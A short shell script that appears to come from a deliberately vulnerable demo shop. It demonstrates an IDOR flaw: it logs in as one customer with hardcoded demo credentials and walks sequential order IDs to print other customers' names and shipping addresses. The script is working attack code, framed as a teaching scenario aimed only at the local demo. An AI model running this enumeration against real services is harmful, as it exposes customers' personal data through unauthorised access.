#!/bin/sh
# Scenario 03 - A01 Broken Access Control (IDOR) on order detail.
#
# Logs in as one ordinary customer (Ben) and reads every other customer's order
# by walking the sequential order ids. Each order exposes the customer's name,
# shipping address and items. Targets only this demo shop.
#
# Usage: scenarios/03_order_idor.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"
JAR=$(mktemp)
trap 'rm -f "$JAR"' EXIT

echo "Target: $BASE"
echo "Logging in as ben@example.com (an ordinary customer)..."
curl -fsS -c "$JAR" -X POST "$BASE/api/login" \
  -H 'Content-Type: application/json' \
  --data '{"email":"ben@example.com","password":"fussball2024"}' > /dev/null
echo

echo "Reading orders 1001-1005 with Ben's session:"
echo
printf '  %-7s %-16s %s\n' "order" "customer" "ships to"
printf '  %-7s %-16s %s\n' "-----" "--------" "--------"
order=1001
while [ "$order" -le 1005 ]; do
  curl -fsS -b "$JAR" "$BASE/api/orders/$order" \
    | ORDER="$order" python3 -I -c '
import json, os, sys
o = json.load(sys.stdin)["order"]
print("  %-7s %-16s %s" % (os.environ["ORDER"], o["ship_name"], o["ship_address"]))'
  order=$((order + 1))
done
echo
echo "One customer account read every order. See docs/scenarios/03-order-idor.en.md."
